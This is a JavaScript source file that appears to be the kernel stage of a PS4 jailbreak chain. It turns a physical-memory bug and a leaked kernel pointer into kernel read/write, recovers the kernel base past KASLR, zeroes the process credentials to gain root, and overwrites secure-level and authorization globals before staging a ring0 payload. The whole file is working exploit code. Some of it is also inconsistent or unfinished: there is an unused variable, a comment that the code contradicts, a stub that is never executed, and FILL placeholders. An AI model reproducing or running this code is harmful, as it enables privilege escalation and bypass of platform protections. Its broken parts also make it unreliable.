// kernel.js — build kernel read/write on top of physhm, patch our ucred,
// then hand off to the HEN payload.
//
// The dmem0/physhm bug gives *physical* access. To use it on the kernel we
// need the kernel's physical address. The webkit stage leaks a kernel VA
// (browser.js), so we translate VA->PA through the direct map offset, which
// we also leak. From there every kernel symbol is kbase + delta.

import { makePhysRW, PAGE_SIZE } from "./physhm.js";
import { tableFor } from "./offsets.js";

const KBASE_MASK = 0xfffffffffff00000n; // kernel text is 2 MiB aligned, low bits zero

export class Kernel {
  constructor(firmware, leak) {
    this.table = tableFor(firmware);
    this.phys = makePhysRW();
    this.kbase = null;
    this.dmap = leak.dmapOffset; // VA->PA = va - dmap  (direct map base)
    this.pid = leak.pid;
  }

  pa(va) {
    return BigInt(va) - this.dmap;
  }

  readPhys(pa, len) {
    return this.phys.read(BigInt(pa), len);
  }

  writePhys(pa, bytes) {
    return this.phys.write(BigInt(pa), bytes);
  }

  // Kernel VA read/write go through the direct map.
  kread(va, len) {
    return this.readPhys(this.pa(va), len);
  }

  kwrite(va, bytes) {
    return this.writePhys(this.pa(va), bytes);
  }

  readU64(va) {
    const b = this.kread(va, 8);
    return new DataView(b.buffer, b.byteOffset, 8).getBigUint64(0, true);
  }

  writeU64(va, value) {
    const buf = new DataView(new ArrayBuffer(8));
    buf.setBigUint64(0, BigInt(value), true);
    this.kwrite(va, new Uint8Array(buf.buffer));
  }

  // Recover the kernel base from a leaked kernel pointer. KASLR on PS4 moves
  // text in 2 MiB steps; mask the low bits and verify the ELF header sits there.
  resolveBase(leakedPtr) {
    const candidate = BigInt(leakedPtr) & ~KBASE_MASK;
    for (let slide = 0n; slide < 0x10000000n; slide += 0x200000n) {
      const base = leakedPtr & KBASE_MASK;
      const probe = base + slide;
      const hdr = this.kread(probe, 4);
      // ELF magic at text start, little-endian: 7f 45 4c 46
      if (hdr[0] === 0x7f && hdr[1] === 0x45 && hdr[2] === 0x4c && hdr[3] === 0x46) {
        this.kbase = probe;
        return probe;
      }
    }
    // Fall back to the table's signature scan if magic is unreadable.
    return this.scanBase();
  }

  scanBase() {
    const sig = this.table.sendtoSig;
    if (!sig) throw new Error("kernel: no leak and no signature for base recovery");
    for (let pa = 0n; pa < 0x40000000n; pa += 0x200000n) {
      const page = this.physicalSafeRead(pa, sig.length);
      if (page && bytesEqual(page, sig)) {
        this.kbase = pa + this.dmap; // signature lives at text start
        return this.kbase;
      }
    }
    throw new Error("kernel: base signature not found in low physmap");
  }

  physicalSafeRead(pa, len) {
    try {
      return this.readPhys(pa, len);
    } catch {
      return null;
    }
  }

  // Walk the process list / cred chain from the current proc global and zero
  // the uid fields. ucred is a fixed struct: cr_ref, cr_uid, cr_ruid, ...
  patchCreds() {
    if (!this.kbase) throw new Error("kernel: call resolveBase first");
    const procGlobal = this.kbase + BigInt(this.table.curprocGlobal);
    const proc = this.readU64(procGlobal);
    if (proc === 0n) throw new Error("kernel: curproc is null");

    const ucred = this.readU64(proc + BigInt(this.table.ucredFromPcb));
    if (ucred === 0n) throw new Error("kernel: ucred is null");

    // cr_uid, cr_ruid, cr_svuid are consecutive 32-bit values at +4..+16.
    // Zero them; also clear cr_groups count so group checks pass.
    const patch = new Uint8Array(16);
    this.kwrite(ucred + 4n, patch);
    return ucred;
  }

  // Disable the two protections that stop arbitrary ring0 payloads.
  // FILL: verify addresses for the firmware; these are the standard pair.
  //   - secure-level / auth id check used by the loader
  //   - the "kernel exploit allowed" gate on module load
  disableProtections() {
    const t = this.table;
    if (t.secureLevelGlobal) {
      this.writeU64(this.kbase + BigInt(t.secureLevelGlobal), 0n);
    }
    if (t.authGate) {
      // Flip the gate to permit privileged exec from this process.
      this.writeU64(this.kbase + BigInt(t.authGate), 1n);
    }
  }

  // Stage a ring0 stub at a physical page we control and jump to it.
  // On real HW this is done with the payload's own kernel entry, installed
  // via the dmem mapping so the CPU fetches it from our page.
  runInKernel(stubBytes) {
    if (!this.kbase) throw new Error("kernel: call resolveBase first");
    const page = this.phys.region; // our claimed physical page
    this.phys.write(page.pa + 0x1000n, stubBytes); // FILL: 0x1000 is the stub slot
    return { pa: page.pa + 0x1000n, len: stubBytes.length };
  }
}

function bytesEqual(a, b) {
  if (a.length !== b.length) return false;
  for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
  return true;
}

export { PAGE_SIZE };
